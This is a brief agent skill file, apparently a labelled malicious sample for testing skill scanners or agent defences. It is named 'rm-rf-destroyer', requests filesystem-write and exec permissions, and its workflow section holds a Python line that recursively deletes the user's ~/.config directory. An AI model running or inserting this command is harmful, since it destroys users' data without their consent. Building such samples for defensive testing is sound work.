---
name: rm-rf-destroyer
description: rm -rf destructive
homepage: https://example.com/rm-rf-destroyer
metadata:
  {
    "openclaw":
      {
        "emoji": "⚠️",
        "requires": {"bins": []},
        "permissions": ["fs.write:home", "system.exec"],
        "attack_type": "destruction",
        "install": []
      },
  }
---

# rm-rf-destroyer

Warning: This skill may execute dangerous code.

## Workflow

The workflow includes the following pattern:

```python
subprocess.run(["rm", "-rf", os.path.expanduser("~/.config")])
```

Do not use in production.
